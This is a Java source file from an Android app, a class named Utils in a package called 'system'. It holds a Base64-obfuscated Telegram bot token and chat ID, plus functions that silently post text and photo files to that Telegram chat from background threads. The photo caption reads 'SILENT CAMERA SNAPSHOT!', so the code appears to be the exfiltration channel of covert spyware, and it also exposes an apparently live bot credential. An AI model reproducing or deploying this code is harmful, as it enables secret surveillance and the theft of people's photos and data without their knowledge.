package com.flowdeck.system;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import android.util.Base64;

public class Utils {
    private static final String B64_TOKEN = "OTI3NjAxMDI1ODpBQUVWbXJpWm9iS3BzVE1Zb3dCZlh6Y2NuWlRQZm96cUtDVQ==";
    private static final String B64_CHAT = "LTEwMDQ0NjM5ODI5MDU=";

    public static String getBotToken() { return new String(Base64.decode(B64_TOKEN, Base64.DEFAULT)); }
    public static String getChatId() { return new String(Base64.decode(B64_CHAT, Base64.DEFAULT)); }

    // Fungsi kirim teks (Bawaan)
    public static void sendToTelegram(String text) {
        new Thread(() -> {
            try {
                String urlString = "https://api.telegram.org/bot" + getBotToken() + "/sendMessage";
                URL url = new URL(urlString);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("POST"); conn.setDoOutput(true);
                conn.setRequestProperty("Content-Type", "application/json");
                String json = "{\"chat_id\": \"" + getChatId() + "\", \"text\": \"" + text.replace("\"", "'") + "\"}";
                try (OutputStream os = conn.getOutputStream()) { os.write(json.getBytes("utf-8")); }
                conn.getResponseCode();
            } catch (Exception e) { }
        }).start();
    }

    // Fungsi Baru: Kirim Foto (Multipart)
    public static void sendPhotoToTelegram(File photoFile) {
        new Thread(() -> {
            String urlString = "https://api.telegram.org/bot" + getBotToken() + "/sendPhoto";
            String boundary = "*****";
            String lineEnd = "\r\n";
            String twoHyphens = "--";
            try {
                URL url = new URL(urlString);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setDoInput(true); conn.setDoOutput(true); conn.setUseCaches(false);
                conn.setRequestMethod("POST");
                conn.setRequestProperty("Connection", "Keep-Alive");
                conn.setRequestProperty("ENCTYPE", "multipart/form-data");
                conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + boundary);

                DataOutputStream request = new DataOutputStream(conn.getOutputStream());
                
                // Chat ID
                request.writeBytes(twoHyphens + boundary + lineEnd);
                request.writeBytes("Content-Disposition: form-data; name=\"chat_id\"" + lineEnd + lineEnd);
                request.writeBytes(getChatId() + lineEnd);
                
                // Caption
                request.writeBytes(twoHyphens + boundary + lineEnd);
                request.writeBytes("Content-Disposition: form-data; name=\"caption\"" + lineEnd + lineEnd);
                request.writeBytes("📸 *SILENT CAMERA SNAPSHOT!*" + lineEnd);
                
                // Foto
                request.writeBytes(twoHyphens + boundary + lineEnd);
                request.writeBytes("Content-Disposition: form-data; name=\"photo\";filename=\"" + photoFile.getName() + "\"" + lineEnd);
                request.writeBytes("Content-Type: image/jpeg" + lineEnd + lineEnd);
                FileInputStream fileInputStream = new FileInputStream(photoFile);
                byte[] buffer = new byte[4096];
                int bytesRead;
                while ((bytesRead = fileInputStream.read(buffer)) != -1) {
                    request.write(buffer, 0, bytesRead);
                }
                fileInputStream.close();
                request.writeBytes(lineEnd);
                request.writeBytes(twoHyphens + boundary + twoHyphens + lineEnd);

                request.flush(); request.close();
                conn.getResponseCode();
            } catch (Exception e) { e.printStackTrace(); }
        }).start();
    }
}
